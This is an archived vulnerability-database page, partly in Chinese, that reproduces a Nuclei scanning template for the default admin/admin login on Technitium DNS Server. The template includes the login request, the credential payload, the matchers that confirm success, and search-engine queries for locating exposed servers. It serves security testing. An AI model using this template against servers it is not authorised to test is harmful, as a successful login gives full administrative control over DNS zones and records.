---
title: 'technitium-dns-server-default-login: Technitium DNS Server - Default Login'
cve: ''
severity: 高危
type: ''
vendor: technitium
product: dnsserver
published: '2026-11-29'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/technitium/technitium-dns-server-default-login.yaml
biupoc_url: https://poc.biu.life/ti/REmXXtY4j1SAEvcKodFSDkaYpaiYRxuF7Ii2H3qvYzQU2YFcWNDwplg_QHVhhS2IcnMXaMibolnhnnQ5DgzHOwBeGpnuD316zHjumIFc7qV2Vw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/technitium/technitium-dns-server-default-login.yaml
---

# technitium-dns-server-default-login: Technitium DNS Server - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/REmXXtY4j1SAEvcKodFSDkaYpaiYRxuF7Ii2H3qvYzQU2YFcWNDwplg_QHVhhS2IcnMXaMibolnhnnQ5DgzHOwBeGpnuD316zHjumIFc7qV2Vw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：dnsserver
- **收录日期**：2026-11-29
- **PoC 状态**：Public

## 描述

Technitium DNS Server creates the built-in administrator account admin with the password admin on first start unless DNS_SERVER_ADMIN_PASSWORD or DNS_SERVER_ADMIN_PASSWORD_FILE is set, and the password stays valid until it is changed. An attacker who logs in to the web console with these credentials gets the Administrators group and can change zones and records, blocking lists, forwarders, DHCP scopes, installed DNS apps, users and server settings.

## PoC

```yaml
id: technitium-dns-server-default-login

info:
  name: Technitium DNS Server - Default Login
  author: s4e-io
  severity: high
  description: |
    Technitium DNS Server creates the built-in administrator account admin with the password admin on first start unless DNS_SERVER_ADMIN_PASSWORD or DNS_SERVER_ADMIN_PASSWORD_FILE is set, and the password stays valid until it is changed. An attacker who logs in to the web console with these credentials gets the Administrators group and can change zones and records, blocking lists, forwarders, DHCP scopes, installed DNS apps, users and server settings.
  reference:
    - https://github.com/TechnitiumSoftware/DnsServer/blob/v15.6.2/APIDOCS.md#login
    - https://github.com/TechnitiumSoftware/DnsServer/blob/v15.6.2/DnsServerCore/Auth/AuthManager.cs
    - https://github.com/TechnitiumSoftware/DnsServer/blob/v15.6.2/DockerEnvironmentVariables.md
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:technitium:dnsserver:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    vendor: technitium
    product: dnsserver
    shodan-query: http.title:"Technitium DNS Server"
    fofa-query: title="Technitium DNS Server"
  tags: technitium,dns,default-login

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "<title>Technitium DNS Server</title>", "js/main.js")'
        condition: and
        internal: true

  - raw:
      - |
        POST /api/user/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        user={{username}}&pass={{password}}&includeInfo=true

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - admin

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "application/json")'
          - 'contains_all(body, "\"username\":\"admin\"", "\"dnsServerDomain\":", "\"status\":\"ok\"")'
          - 'regex("\"token\":\"[a-f0-9]{64}\"", body)'
        condition: and

    extractors:
      - type: dsl
        dsl:
          - username + ":" + password
# digest: 4a0a00473045022100f1b0243a05a3a0aa19f75d311c6723ce3f6fcf0a6b940808198692c1d1a0f4f902200c06cb4e13ecc852b0a8975cc81026301ef9abcbef315abf86d42e95ad10c081:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_technitium-dns-server-default-login-technitium-dns-server-default-login.yaml`](../../pocs/2026/2026_technitium-dns-server-default-login-technitium-dns-server-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/technitium/technitium-dns-server-default-login.yaml
